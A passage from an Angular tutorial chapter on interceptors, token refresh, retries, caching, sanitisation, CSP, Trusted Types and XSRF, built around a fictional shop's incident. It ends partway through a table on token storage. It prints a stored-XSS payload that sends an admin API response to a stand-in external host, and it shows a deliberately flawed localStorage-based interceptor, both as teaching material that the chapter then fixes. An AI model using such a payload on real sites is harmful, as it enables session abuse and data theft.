---
title: Chapter 9 · HTTP, interceptors and security
track: Angular
date: 2026-12-01
summary: How a 401 storm logged out hundreds of QuickCart shoppers, and how functional interceptors, the fetch backend, single-flight token refresh, correlation IDs, safe retries, caching, sanitisation, CSP, Trusted Types, XSRF and the BFF pattern fixed it in Angular 22.
---

## In short

Every QuickCart screen talks to the backend through `HttpClient`. In year 3 that conversation turns dangerous: tokens expire mid-flight, mobile networks drop, errors arrive without a name, and attackers probe seller content and the cookie-authenticated Admin. Modern Angular gives you one place to handle it all: a short chain of **functional interceptors** around a **fetch-based backend**, with per-request flags carried by **`HttpContextToken`**. Around it sits Angular's built-in security: escaping, sanitisation, XSRF support, CSP nonces and Trusted Types. This chapter builds QuickCart's production chain, and explains why the safest token is one the browser never sees.

> **Go deeper:** the [Security and Identity track](#sec-story) covers this chapter's security parts in full: the [BFF and token-handler pattern](#sec-oauth-flows/h-the-bff-and-token-handler-pattern-tokens-never-reach-the-browser), [CSRF and SameSite](#sec-owasp-web-api/h-6-csrf-and-samesite-requests-the-user-never-meant) and [how to validate a JWT](#sec-tokens).

## The crisis

### Monday 09:00, year 3: the 401 storm

Monday, 09:17. The support queue chimes, then chimes again, and by 09:30 it's one continuous sound. A support agent leans over the partition: "Is the site logging people out on purpose?" Every dashboard is green. And the feature everybody was proud of at breakfast is quietly signing QuickCart's most loyal customers out of their own accounts.

**08:45.** The Storefront team ships **My QuickCart**, an account dashboard that fires **14 requests in parallel** on load: profile, addresses, orders, wishlist, loyalty points, coupons and more.

**09:00.** Access tokens live 15 minutes. Last month the identity team switched on **refresh-token rotation with reuse detection**, which is good practice: each refresh token works once, and if a used one comes back, the server assumes theft and revokes the session.

**09:17.** First ticket: *"Your site keeps logging me out."* By 11:00 there are **380**.

**09:40.** Chetan Mehta, the SRE lead, posts a graph: `POST /auth/refresh` is at **14 times** its normal rate and **38%** of calls fail with `400 invalid_grant`. Vivek Chauhan, who owns the APIs and the BFF, pulls one shopper's log:

```plaintext
09:15:02.110  GET  /api/me/orders   401   access token expired   (13 more 401s follow)
09:15:02.140  POST /auth/refresh    200   refresh token RT1 rotated to RT2
09:15:02.141  POST /auth/refresh    400   RT1 already used: session revoked   (12 more)
09:15:02.300  shopper signed out
```

"Every request does its own refresh," Vivek says. "The first wins. The other thirteen look exactly like a thief replaying a stolen token."

Riya Malhotra, who leads the Storefront team, opens the interceptor Tarun wrote in launch month:

```ts
// auth.interceptor.ts, launch month (simplified)
@Injectable()
export class AuthInterceptor implements HttpInterceptor {
  constructor(private auth: AuthService) {}
  intercept(req: HttpRequest<any>, next: HttpHandler): Observable<HttpEvent<any>> {
    const token = localStorage.getItem('access_token');          // readable by any script
    return next.handle(req.clone({ setHeaders: { Authorization: `Bearer ${token}` } })).pipe(
      catchError((err) => err.status === 401
        ? this.auth.refresh().pipe(                              // every 401 refreshes on its own
            switchMap((t) => next.handle(req.clone({ setHeaders: { Authorization: `Bearer ${t}` } }))))
        : throwError(() => err)),
    );
  }
}
```

One request at a time, it works. Fourteen at once, it's a stampede. On Asha's phone it's worse. She's a shopper in the APAC pilot with a budget Android phone and patchy data, so her 401s trickle back over four seconds and some refreshes start *after* others have finished.

### 11:40: "Something went wrong"

Ishita opens her order **QC-20417** and sees *"Something went wrong. Please try again."* Her screenshot has no time and no reference. That hour there are **11,000 exceptions** on `GET /api/orders/{id}`. "Which one is Ishita's?" Nobody knows. The Storefront never sends a `traceparent` header, and the toast throws away the response body that holds a `traceId`.

### 14:15: Asha's train

Real-user telemetry shows **7%** of API calls from budget phones in the APAC pilot ending with status `0`: the connection dropped. Product pages show an empty grid. By 14:40 Yash Saxena, the eager junior developer, has a PR that adds `retry(3)` to every request. Riya reviews it kindly: "Good instinct. But 'every request' includes `POST /api/orders`." Pallavi Shah, the payments lead, reads over her shoulder. "If the app retries a payment I didn't ask it to retry, we're going to have a long conversation."

### 16:30: the seller description

A security researcher opens a seller account. Their listing description contains:

```html
<p>Great headphones!</p>
<img src="x" onerror="fetch('/api/admin/me').then(r => r.text()).then(t => navigator.sendBeacon('https://researcher.example/c', t))">
```

On the Storefront, Angular's sanitiser strips `onerror`. But Admin's **listing review** screen uses a third-party preview widget that writes the description straight into `element.innerHTML`. The payload runs in a support agent's browser and beacons out the agent's profile. The `HttpOnly` cookie wasn't stolen. "It didn't need the cookie," Riya says. "It *was* the agent."

### Friday: the pentest report

One **High** finding: *CSRF on `POST /api/refunds`.* Admin's session cookie was set to `SameSite=None` for an embedded reporting iframe, and an old endpoint accepts form posts with no anti-forgery check. A hidden form on *any* website can refund an order while an agent is signed in. "In theory," says Vivek. "I don't do theory with refunds," says Pallavi.

### The whiteboard

Naina Oberoi, the CTO, writes five lines (*logouts, untraceable errors, flaky networks, XSS, CSRF*) and asks: "What does it cost, and what happens at 3 a.m.?"

"One chain and a few rules," you say. "Every request already passes through one place. We make it smart: one token refresh at a time, a trace ID on every call, retries only where safe, errors with a reference. Then the rules: Angular sanitises and nobody bypasses it, the server sanitises too, CSP and Trusted Types back it up, and Admin gets XSRF tokens. Later, tokens move into a BFF. About a week. And at 3 a.m., Chetan gets a trace ID instead of a screenshot."

> **Mini-challenge:** In the war room, someone suggests the quick fix: "Make access tokens live 24 hours instead of 15 minutes. Fewer expiries, fewer storms." What does that buy, and what does it cost?

<details><summary>Answer</summary>

It delays the storm; it doesn't end it. Fourteen parallel 401s still race at hour 24, just less often. Meanwhile a stolen access token works for a day instead of 15 minutes, and access tokens usually can't be revoked before they expire. Fix the stampede with single-flight refresh, and keep tokens short-lived.

</details>

## How it works in plain English

### `HttpClient`: a typed post office

`HttpClient` is a counter: you hand over a letter and get a tracking slip, an `Observable`. **Nothing is sent until someone subscribes**, and **every subscription sends it again** (which is exactly how `retry` works). And **the type is a promise, not a check**: `http.get<Product>(url)` tells the compiler "trust me", so if Vivek renames `price`, your code compiles and shows `undefined`. At important boundaries, validate; `httpResource` has a `parse` option that pairs well with Zod. `HttpParams` is **immutable** (`params.set()` returns a new object), and Angular 22.3 added `HttpClient.query()` for the new HTTP `QUERY` method, a safe request that may carry a body.

**A worked example: the rename that compiled.** Vivek renames `price` to `unitPrice` in the product DTO on a Tuesday. The Storefront still declares `http.get<Product>(url)` with `price: number`. The build is green, because the compiler only checked your *declaration* against your *template*. In production, `{{ p.price | currency }}` gets `undefined`, and the currency pipe renders an empty string: no error, no NaN, just a tile with no price. A `parse` function at the boundary (or a contract test, [Chapter 14](#ng-testing/h-contract-tests-with-the-net-api)) turns that silent blank into a loud failure on the day Vivek's change lands.

> **Boundary check:** `HttpClient` moves bytes and tells the compiler a story about their shape. It doesn't validate, cache, retry or authenticate by itself; every one of those is a choice you add, in the chain or at the call site.

**Edge cases and exceptions:**

- **Two subscribers, two requests.** A template with two `async` pipes on the same observable fires the request twice. Share it, or read it once into a signal with `toSignal` or `httpResource`.
- **`params.set()` without reassigning** does nothing, because `HttpParams` is immutable. The request silently goes without the filter. Always write `params = params.set(...)`.

### The backend: fetch is the default in v22

Under the counter sits the **backend**, which talks to the network. **In Angular 22, `FetchBackend` is the default**, so SSR on Node needs no XHR emulation and `withFetch()` is **deprecated** (delete it). Fetch can't report *upload* progress, so for a progress bar, opt back into XHR with `withXhr()` (shape only; check the HTTP guide for your version).

```text
your code -> HttpClient -> interceptor chain
          -> FetchBackend -> network
```

**An exception worth knowing:** seller image uploads in Admin need a progress bar, so that one app opts back into XHR with `withXhr()`. The Storefront, which never uploads, stays on fetch. If your monitoring SDK only tracks XHR, check it after the switch (see the war stories below).

### Interceptors: security lanes at the airport

An interceptor is a function every request passes through on the way out, and every response passes back through on the way in. Picture airport security: passengers go through lane 1, 2, 3, then board; coming home they pass the lanes **in reverse**. A lane can stamp the passenger (add a header), turn them back early (return a cached response), send them again (retry), or swap their boarding pass and send them again (refresh a token). Where the analogy breaks: a retry sends the passenger back through only the lanes *after* the retry lane, not the whole airport, which is exactly why the order of the array matters.

```ts
export const helloInterceptor: HttpInterceptorFn = (req, next) =>
  next(req.clone({ setHeaders: { 'X-Client': 'storefront' } }));   // requests are immutable: clone
```

It runs in an **injection context**, so call `inject()` at the top of the function, never in later callbacks. Register the chain once with `provideHttpClient(withInterceptors([...]))`:

```mermaid
sequenceDiagram
  participant API as ProductApi
  participant C as correlation
  participant E as error
  participant K as cache
  participant R as retry
  participant A as auth
  participant B as FetchBackend
  API->>C: GET product
  C->>E: plus traceparent
  E->>K: unchanged
  K->>R: cache miss
  R->>A: attempt 1 with timeout
  A->>B: plus Bearer token
  B-->>A: 200 response
  A-->>R: response
  R-->>K: response
  K-->>E: stored for 30 s
  E-->>C: response
  C-->>API: typed body
```

> **Aha!** Array order is the order on the way out, so the **first** interceptor sees the request first and the response **last**. Put wrapping concerns first (correlation, error mapping) and per-attempt concerns last, nearest the network (auth).

> **Mini-challenge:** Yash swaps the order to `[authInterceptor, retryInterceptor]`. A request gets a 503, and while it waits to retry, another request refreshes the token. What goes wrong?

<details><summary>Answer</summary>

With auth *outside* retry, auth stamps the token once and retry re-sends that already-stamped request, so the retry carries the **old, expired token** and gets a 401. With retry outside auth, every attempt flows through auth again and picks up the current token.

</details>

> **Boundary check:** interceptors see only traffic that goes through `HttpClient`. A direct `fetch()` call, an `<img src>`, a third-party SDK's own network code and a service worker's requests all bypass the chain, so "every request gets a trace ID and a token" really means "every `HttpClient` request does".

**Edge cases and exceptions:**

- **`inject()` inside a callback** (in `catchError` or `switchMap`) throws, because the injection context has ended by then. Inject at the top of the function and close over the result.
- **A second `provideHttpClient()`** in a lazy route's `providers` creates a separate `HttpClient` with **none** of the root's interceptors: requests from that route skip auth and correlation. Add `withRequestsMadeViaParent()` there if you really need a child client, or, better, don't provide it twice.

> **Legacy vs modern:** Class interceptors implementing `HttpInterceptor`, registered via `HTTP_INTERCEPTORS` with `HttpClientModule` (deprecated since v18), were ordered by provider position, which could be scattered across modules. `withInterceptorsFromDi()` keeps old ones running while you migrate.

### `HttpContextToken`: sticky notes on the envelope

Some requests need special treatment: "don't cache this", "I'll handle errors myself", "this *is* the refresh call". A fake header would travel to the server. Instead, attach **typed sticky notes that never leave the browser**:

```ts
export const SILENT_ERRORS = new HttpContextToken<boolean>(() => false);   // typed, with a default
http.get<Coupon>('/api/coupons/WELCOME10', { context: new HttpContext().set(SILENT_ERRORS, true) });
// in an interceptor:  if (req.context.get(SILENT_ERRORS)) { ... }
```

The context is **mutable and shared** with clones, so one interceptor can leave a note for another: QuickCart's correlation interceptor writes the trace ID going out, and the error interceptor reads it when a failure comes back.

> **Boundary check:** a context token can change what *your* interceptors do and nothing else. If the server must behave differently (a different API version, a dry run), that's a real header or query parameter, documented in the API contract.

**An exception worth knowing: retries share the note.** Because the context travels with clones, every retry attempt sees the same values. That's what you want for `TRACE_ID`, and a trap if an interceptor writes a counter there expecting a fresh one per attempt.

### Single-flight token refresh: one person goes to the key cutter

The office door code changes at 9:00. Fourteen colleagues each phone security for the new code; security sees fourteen calls for one badge and locks it. The fix: **the first person phones, everyone else waits, and the new code is shared.** In code, keep *one* in-flight refresh observable and hand it to every caller:

```mermaid
sequenceDiagram
  participant R1 as Request 1
  participant RN as Requests 2 to 14
  participant A as authInterceptor
  participant S as AuthSession
  participant T as BFF token endpoint
  R1->>A: 401
  A->>S: refresh
  S->>T: POST /auth/refresh
  RN->>A: 13 more 401s
  A->>S: refresh
  S-->>A: the same in-flight refresh
  T-->>S: new access token
  S-->>A: token for all 14 waiters
  A->>A: replay all 14 with the new token
```

Three details make it production-grade:

1. **Stragglers.** On Asha's network, a request sent with the *old* token can return 401 *after* the refresh finished. If the token it was sent with isn't the current one, replay with the current one; don't refresh again.
2. **Refresh failure** means the session is over: clear the token and pass the *original* 401 up so the error interceptor sends the shopper to sign in.
3. **No loops.** The replay goes to `next()`, *downstream* of the auth interceptor, so it never comes back through it.

Add **proactive refresh** a minute before expiry so most users never see a 401.

Here's the dashboard load from 09:15:02, replayed before and after the fix:

| | Launch-month interceptor | Single-flight refresh |
|---|---|---|
| 401s from the 14 parallel calls | 14 | 14 |
| `POST /auth/refresh` calls | 14 | **1** |
| Refreshes rejected as token reuse | 13, and the session is revoked | 0 |
| Replayed API calls | 1 | 14, all with the new token |
| What the shopper sees | Signed out | A dashboard a moment slower than usual |

Where the key-cutter analogy breaks: the office has one front desk, but a browser has as many as the shopper has **tabs**. Each tab has its own memory, so each tab has its own single flight.

```mermaid
sequenceDiagram
  participant T1 as Tab 1
  participant T2 as Tab 2
  participant AU as Auth endpoint
  Note over T1,T2: both tabs share one HttpOnly refresh cookie, RT1
  T1->>AU: refresh with RT1
  T2->>AU: refresh with RT1, a few ms later
  AU-->>T1: new access token, cookie rotated to RT2
  AU-->>T2: 400 invalid_grant, RT1 reused, session revoked
  Note over T1,T2: both tabs are signed out
```

> **Boundary check:** single-flight refresh is per JavaScript context: one tab, one worker. It doesn't coordinate tabs or fix a refresh endpoint that is itself down, and behind a BFF it isn't needed at all.

**Edge cases and exceptions:**

- **Several tabs.** Coordinate across tabs with the Web Locks API (`navigator.locks.request('qc-refresh', ...)`) or a `BroadcastChannel`, so one tab refreshes and the others read the result. Some identity providers also allow a short reuse grace period for a just-rotated refresh token; check yours. The BFF ends the problem entirely.
- **A laptop that slept.** Timers pause during sleep, so the proactive refresh fires late, after expiry. The 401 path handles it; that's why you need both.

> **Mini-challenge:** Asha opens My QuickCart in two tabs on her phone and leaves both for twenty minutes. Both proactive timers fire within a second of each other. With the code in this chapter, what happens, and what's the smallest fix?

<details><summary>Answer</summary>

Each tab has its own `AuthSession`, so both send a refresh with the same cookie. The first rotates it; the second looks like a replay, and reuse detection signs Asha out of both tabs. The smallest fix: take a Web Lock, then re-check whether another tab already refreshed before calling the endpoint. The durable fix is the BFF.

</details>

> **Watch out!** The refresh call passes through your interceptors too. Mark it with a `SKIP_AUTH` context token, or auth attaches an expired token to the request meant to replace it.

### Errors that explain themselves: ProblemDetails

ASP.NET Core describes errors in a standard shape, **Problem Details** (RFC 9457, successor to RFC 7807), sent as `application/problem+json`, once Vivek adds `builder.Services.AddProblemDetails()`:

```json
{ "title": "Order temporarily unavailable", "status": 503, "detail": "We couldn't load this order right now.",
  "traceId": "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01" }
```

Validation failures add an `errors` dictionary that [Chapter 8](#ng-forms) maps onto form fields. QuickCart's error interceptor turns *every* failure into one `ApiError` with a `kind` the UI can switch on (`offline`, `timeout`, `validation`, `unauthenticated`, `server` and so on) plus a trace ID. In recent ASP.NET Core versions `traceId` holds the full W3C ID; its middle 32 hex characters are the **trace ID**, which Application Insights stores as `operation_Id`. Show the first eight to the user ("Ref 4BF92F35") and support finds the server trace in seconds.

**The everyday analogy:** a hospital wristband. A patient can't explain their own medical history, but anyone can read the band and pull the right file. "Something went wrong" is a patient with no band.

**Edge cases and exceptions:**

- **Errors that aren't Problem Details.** A gateway or load balancer in front of the API can answer a `502` with its own HTML page. Then `err.error` is a string, so `toApiError` keeps the **client's** trace ID, which still finds the request in the logs if the gateway forwarded `traceparent`.
- **Blob and text responses.** For a request made with `responseType: 'blob'`, the error body arrives as a `Blob` too. Read it with `await err.error.text()` and parse it yourself before mapping.

> **Boundary check:** the `detail` text is shown to customers, so it must never contain stack traces, SQL or internal hostnames. ASP.NET Core only adds exception details in development; check that production configuration really is production.

### Correlation IDs: a passport stamp from the browser

The [observability chapter](#services-observability) shows how the W3C **`traceparent`** header carries one trace ID through every backend service. QuickCart's missing hop was the browser. If the Storefront starts the trace, the ID exists *before* the request leaves the phone, so even a request that never reaches the server has an ID.

```plaintext
traceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01
             version  trace ID: same for the whole journey   parent span ID   01 = sampled
```

Why not a custom `X-Correlation-ID`? Application Insights, OpenTelemetry and API Management understand `traceparent` automatically and build a span tree from it; a custom header is one flat ID every service must be taught to read. Two rules: **first-party URLs only** (elsewhere it leaks IDs, and a custom header on a cross-origin call triggers a CORS preflight), and **one owner** (if the Application Insights JavaScript SDK also adds correlation headers, pick one and check the network tab; [Chapter 16](#ng-azure-deploy) sets up the SDK). Support can now query `union requests, dependencies, exceptions | where operation_Id == "4bf92f35..."` and see Ishita's whole journey.

**An exception worth knowing: the sampled flag is a request.** The browser sends `01`, "sampled". Many backends use a parent-based sampler that respects the parent's decision, so every browser-started trace may be kept at full rate. If ingestion costs jump after this change, check the sampler configuration.

Here's that journey end to end, from the failed call to the support query:

```mermaid
sequenceDiagram
  participant SF as Storefront
  participant OA as Orders API
  participant AI as Application Insights
  participant SU as Support
  Note over SF: correlationInterceptor starts trace 4bf92f35
  SF->>OA: GET /api/orders/QC-20417 with traceparent
  OA->>AI: request and exception stored under operation_Id 4bf92f35
  OA-->>SF: 503 problem+json with the same traceId
  SF->>SF: errorInterceptor maps it to an ApiError of kind server
  Note over SF: Ishita sees Ref 4BF92F35 in the toast
  SU->>AI: query where operation_Id is 4bf92f35
  AI-->>SU: every request, dependency and exception in her journey
```

### Retries, backoff and jitter: knocking politely

A retry turns most of Asha's dropped connections into a short pause, if you follow four rules:

1. **Only retry what's safe to repeat.** `GET`, `HEAD` and `OPTIONS` are *idempotent*: twice equals once. `POST /api/orders` is not. A write that must be retried needs an **idempotency key** the server de-duplicates ([Messaging Chapter 2](#messaging-delivery)).
2. **Only retry failures that might pass**: status `0`, `408`, `429`, `502`, `503`, `504` and timeouts. A `400` fails forever; a `500` is usually a bug.
3. **Back off exponentially, with jitter**: wait longer each time and pick a *random* delay up to that ceiling. Without jitter, ten thousand phones that failed together retry in the same millisecond, the **thundering herd**. Honour `Retry-After`.
4. **Retry in one layer only.** Three layers that each make three attempts turn one tap into 27 calls ([Services Chapter 5](#services-resilience), [System Design: resilience](#sd-resilience)).

```text
attempt 1  x 503       -> wait 0..300 ms
attempt 2  x status 0  -> wait 0..600 ms
attempt 3  ok
```

The same rules as the decision QuickCart's retry interceptor makes on every failure:

```mermaid
flowchart TB
  f1["A request fails"] --> q1{"Idempotent method?<br/>GET, HEAD or OPTIONS"}
  q1 -->|"no"| x1["Pass the error up<br/>writes are never retried here"]
  q1 -->|"yes"| q2{"Transient failure?<br/>status 0, 408, 429, 502, 503, 504<br/>or a timeout"}
  q2 -->|"no"| x2["Pass the error up<br/>a 400 fails forever"]
  q2 -->|"yes"| q3{"Attempts left?"}
  q3 -->|"no"| x3["Pass the last error up"]
  q3 -->|"yes"| w1["Wait for Retry-After, or a random delay<br/>up to a doubling ceiling, capped at 5 s"]
  w1 --> r1["Send again<br/>auth stamps the newest token"]
  r1 -->|"fails again"| q2
```

In the APAC pilot, two retries with full jitter cut user-visible failures on budget phones from **7%** to about **0.4%**. The same interceptor adds a **timeout** per attempt with the RxJS `timeout` operator, because a hung request is worse than a failed one. (Recent versions also accept a `timeout` request option; check the API for yours.)

**A worked example: why 0.4% and not 0.03%.** If every attempt failed independently with a 7% chance, three attempts would all fail only 0.07 × 0.07 × 0.07 ≈ 0.03% of the time. QuickCart measured about **0.4%**, more than ten times worse. The difference is that failures **cluster**: when Asha's train enters a tunnel, the first attempt and both retries, all within about a second, fail together. Retries rescue blips; they can't rescue a tunnel. That's why the product page also shows a "Try again" button instead of retrying forever.

> **Boundary check:** client retries multiply load exactly when the server can least afford it. With two retries, an outage turns every shopper's request into three, so server-side retry budgets and rate limits still matter ([Design Patterns: retry with backoff and jitter](#dp-resilience/h-pattern-retry-with-exponential-backoff-and-jitter)). And a retry never makes an unsafe write safe.

**Edge cases and exceptions:**

- **Status `0` isn't always the network.** A CORS rejection, an ad blocker or a mixed-content block also surface as status `0`, and retrying them just wastes three attempts.
- **A long `Retry-After`.** If the server says "come back in 120 seconds", a user-facing call shouldn't come back after 5. QuickCart's interceptor gives up instead of retrying early, and the error interceptor shows its usual toast with a reference.
- **Writes that must survive a dropped connection,** like placing an order, need an idempotency key and a server that remembers it ([Services: how an idempotency key works](#services-resilience/h-how-an-idempotency-key-works)), then a deliberate retry at the call site, not in this interceptor.

> **Watch out!** `HttpClient` emits a "sent" event before the response, so `timeout(10_000)` measures *inactivity* between events, not total time. For JSON calls that's the same thing; for long downloads, each progress event resets the clock.

### Caching, and the SSR transfer cache

When five widgets ask for the same category list within a second, you need one call, not five. QuickCart's **caching interceptor** keeps successful `GET`s for a short TTL and shares *in-flight* requests. It's **opt-in per request** via a `CACHE_TTL_MS` token, and a successful write clears cached reads in the same resource family. Don't cache checkout prices or stock (stale is wrong), personal data on shared machines (Gopal, an operations manager, runs Admin on a shared warehouse PC ten hours a day, so clear on sign-out), or responses that vary by a header the key ignores, such as `Accept-Language`. For anything else, HTTP caching with `Cache-Control` and `ETag` is free and shared across tabs ([System Design: caching](#sd-caching)).

**A worked example.** On a category page, five widgets ask for `/api/catalog/categories` within one second. The first request goes to the network, the next four join it in flight, and for 30 seconds memory answers. When an admin renames a category with a `PATCH` to `/api/catalog/categories/42`, its success clears every cached `/api/catalog...` read.

**Edge cases and exceptions:**

- **A read that lands after a write.** A `GET` already in flight when the `PATCH` succeeds can finish afterwards and store the old data for another 30 seconds. For data where that matters, keep a version counter per family and refuse to store a response that started before the last invalidation.
- **Memory on long sessions.** Gopal's Admin tab stays open for ten hours, which is why `HttpCache` caps its entries at 200 and evicts the oldest.

> **Boundary check:** this cache lives in one tab's memory. It doesn't survive a reload, isn't shared across tabs and is no substitute for HTTP caching or a CDN. It exists to stop one page asking the same question five times.

When the server renders a product page ([Chapter 12](#ng-ssr)) it calls the product API, and without help the browser would call it again while hydrating. The **HTTP transfer cache**, part of `provideClientHydration()` and tuned with `withHttpTransferCacheOptions(...)`, embeds server responses in the HTML and answers the browser's identical requests from them. By default it caches `GET` and `HEAD` and skips requests with an `Authorization` header; a single request can opt out with `transferCache: false`.

> **Watch out!** The transfer cache puts response bodies *inside your HTML*. If Azure Front Door caches that HTML, every visitor gets the same data. Filter `/api/me` and `/api/cart` out on any page a CDN might cache.

For component-level reads, `httpResource` (stable async signals in v22) re-fetches when its signals change, cancels stale requests and exposes `value()`, `isLoading()`, `error()` and `reload()` ([Chapter 6](#ng-rxjs)). It uses `HttpClient`, so **every interceptor here still applies**. Use it for `GET`s; call `HttpClient` directly for writes.

### Angular's XSS shield: escaping and sanitisation

**Cross-site scripting (XSS)** means an attacker's script runs on your page with your user's permissions. Angular's stance: **every value is untrusted until proven otherwise.** Interpolation always escapes, so `{{ description }}` shows `<img onerror=...>` as harmless text. Bindings to dangerous properties are sanitised by **security context**:

| Context | Example binding | What Angular does |
|---|---|---|
| **HTML** | `[innerHTML]` | Keeps safe markup; strips scripts, event handlers, `javascript:` URLs |
| **Style** | `[style.background-image]` | Treated as CSS, the lowest-risk context in modern browsers |
| **URL** | `[href]`, `[src]` on an `img` | Neutralises `javascript:` URLs with an `unsafe:` prefix |
| **Resource URL** | `[src]` on an `iframe` or `script` | Can't be cleaned, so untrusted values are refused with an error |

Templates are code, so never build one from user input. And some APIs **go around Angular entirely**: `nativeElement.innerHTML = ...`, `Renderer2.setProperty(el, 'innerHTML', ...)`, `document.write`, and third-party widgets that do the same, which is exactly how the Admin hole happened.

**The everyday analogy:** a museum that lets visitors pin notes on a public board. Angular is the attendant who reads each note and removes anything that could act rather than just be read. The Admin preview widget was a side door where notes went straight onto the board.

Here's the seller description from 16:30, through each path:

| Path | What happens to `<img src="x" onerror="...">` | Result |
|---|---|---|
| `{{ description }}` | Escaped: shown as literal text | Ugly but safe |
| `[innerHTML]="description"` | Sanitised: the `img` stays, `onerror` is removed | Safe |
| The widget's `element.innerHTML = description` | Written raw; the browser runs `onerror` | The agent's session is used |

**An exception worth knowing: stripped markup surprises sellers.** The sanitiser removes things it can't prove safe, including inline `style` attributes, and logs a warning in development. If sellers complain that colours disappear, give them a safe formatting option (Markdown, a fixed set of classes) rather than a bypass.

> **Boundary check:** Angular's sanitiser protects values that flow through Angular bindings in the browser. It doesn't protect emails, PDFs, the mobile app, server-rendered strings you build by hand, or any DOM write that goes around Angular.

> **Aha!** React's `dangerouslySetInnerHTML`, Vue's `v-html` and Svelte's `{@html}` insert HTML **without** sanitising. Angular's `[innerHTML]` sanitises by default, which is why newcomers from other frameworks sometimes reach for a bypass they don't need.

### `DomSanitizer`, bypassing, and the server

`DomSanitizer.sanitize(SecurityContext.HTML, value)` cleans a value as a binding would. The `bypassSecurityTrust...` family is different: it wraps a value in a "trust me" marker and **Angular stops checking it everywhere downstream**. It's a signed permission slip, and for user content you've signed it for an attacker ([Chapter 3](#ng-directives-pipes)). QuickCart's rules: never bypass user content; bypass only values *you* built from validated parts, in one small reviewed function; and flag `bypassSecurityTrust` with an ESLint `no-restricted-syntax` rule.

Angular only protects Angular. The seller description also feeds emails, the mobile app and a partner feed, so Vivek's API sanitises it **when it's saved**, with an allow-list sanitiser (for .NET, a library such as HtmlSanitizer; evaluate it for your needs). New features accept Markdown instead of HTML. Two independent layers mean one mistake isn't a breach.

> **Mini-challenge:** Sellers can now attach a product video. A pull request adds: `this.url = sanitizer.bypassSecurityTrustResourceUrl('https://www.youtube-nocookie.com/embed/' + seller.videoId)`. The base URL is hard-coded. Is it safe?

<details><summary>Answer</summary>

Not yet. `videoId` is seller input, so a value like `x?autoplay=1&...` or one containing `/../` can steer the iframe somewhere you didn't intend on that host, and the bypass tells Angular to stop checking. Validate first: accept only IDs matching a strict pattern (for example `^[A-Za-z0-9_-]{11}$`), reject everything else, and build the URL in one small reviewed function that the lint rule allows. The bypass is acceptable only after the value is reduced to parts you control.

</details>

### Content Security Policy and Trusted Types

A **Content Security Policy (CSP)** header is a guest list: it tells the browser which scripts, styles and connections the page may use, so an injected `<script>` simply doesn't run.

```plaintext
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-R4nd0m'; style-src 'self' 'nonce-R4nd0m';
  img-src 'self' https://images.quickcart.example; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```

A **nonce** is a random value, fresh per response, marking inline scripts and styles you put there. Angular injects component styles at runtime, so it needs the nonce: put an `ngCspNonce` attribute on the root element in `index.html` (filled in by the server), or provide the `CSP_NONCE` token. The **SSR Storefront** can do this per response. The **static Admin** on Azure Static Web Apps serves identical HTML to everyone, so it uses **hashes** of known inline scripts; recent CLI versions can generate them with an `autoCsp` option under `security` in `angular.json` (check the Security guide), and the header goes in `globalHeaders` in `staticwebapp.config.json`. Many static SPAs accept `style-src 'unsafe-inline'`, since injected styles are far less dangerous than scripts.

**Trusted Types** goes further: the browser refuses *any* plain string in a dangerous sink (`innerHTML`, `script.src`, `eval`) unless it came from a named, approved **policy**. That would have stopped the Admin widget dead. Angular ships its own policies: enable them with `require-trusted-types-for 'script'; trusted-types angular angular#bundler`. A genuine bypass also needs `angular#unsafe-bypass`, so the header documents that you bypass. Check the Security guide for current policy names.

**An exception worth knowing: a nonce in a cached page.** A nonce only works if it's unpredictable per response. If Front Door caches a server-rendered product page, every visitor gets the same nonce until the cache expires. For cacheable public pages, prefer hashes, or accept the weaker guarantee knowingly and keep those pages free of user HTML.

> **Boundary check:** CSP and Trusted Types are the seat belt, not the brakes. They limit what an injected script can do; they don't remove the injection. The sanitiser, the server-side clean-up and the lint rule still have to work.

> **Try this yourself:** Ship every new policy as `Content-Security-Policy-Report-Only` first. Violations are reported, not blocked, so you find the forgotten analytics tag *before* it breaks production.

### CSRF and XSRF tokens: the secret handshake

Admin authenticates with a **session cookie**, and browsers attach cookies automatically, *even when another site triggers the request*. That's **cross-site request forgery (CSRF)**, which Angular calls XSRF. Two layers stop it. **`SameSite=Lax` or `Strict`** cookies aren't sent on most cross-site requests (the pentest only worked because of `SameSite=None`). And an **anti-forgery token**: the server sets a readable `XSRF-TOKEN` cookie, and Angular's built-in XSRF interceptor copies it into an `X-XSRF-TOKEN` header. An attacker's page can make the browser *send* cookies but can't *read* them, so it can't produce the header.

```mermaid
sequenceDiagram
  participant AG as Agent browser
  participant EV as Evil page
  participant BFF as QuickCart BFF
  AG->>BFF: GET /admin
  BFF-->>AG: session cookie and XSRF-TOKEN cookie
  EV->>BFF: hidden form POST /api/refunds, cookies attached
  BFF-->>EV: 400, no valid X-XSRF-TOKEN header
  AG->>BFF: Angular POST /api/refunds with X-XSRF-TOKEN
  BFF-->>AG: 200 refund accepted
```

Configure it with `withXsrfConfiguration({ cookieName, headerName })`. The defaults, `XSRF-TOKEN` and `X-XSRF-TOKEN`, match ASP.NET Core's documented SPA setup. By default Angular adds the header **only to mutating requests (such as `POST`) to relative URLs**, never to `GET`/`HEAD` or absolute URLs, which is one more reason to keep Admin's API same-origin. And `HttpClient` only does the client half: **the server must issue the cookie and validate the header.**

**Edge cases and exceptions:**

- **`SameSite=Lax` still sends cookies on top-level `GET` navigations.** So a `GET` that changes state (an old `GET /api/refunds/approve?id=...`) is still forgeable. Never mutate on `GET`.
- **Same-site isn't same-origin.** `blog.quickcart.example` is the same *site* as `admin.quickcart.example`, so SameSite doesn't stop a compromised subdomain. The XSRF token does.
- **Absolute URLs skip the header.** If someone points Admin at `https://admin-api.quickcart.example/...`, Angular stops adding `X-XSRF-TOKEN` and every write fails, or, worse, someone "fixes" it by disabling validation. Keep Admin's API relative, behind the BFF.

> **Boundary check:** XSRF tokens matter only for cookie-authenticated requests. An API that accepts only a bearer token in the `Authorization` header isn't exposed to classic CSRF, because a forged form can't add that header.

> **Watch out!** XSS defeats CSRF protection: a script on your origin can read `XSRF-TOKEN` and send the header itself. Fix XSS first.

### Where tokens should live, and the BFF

A token is a bearer instrument: **whoever holds it is you**. So "where do we store it?" means "who could steal it?"

| Storage | Readable by injected script? | Survives reload? | CSRF risk? | Verdict |
|---|---|---|---|---|
| `localStorage` | Yes, and sendable anywhere | Yes | No | Avoid. One XSS bug leaks long-lived credentials. |
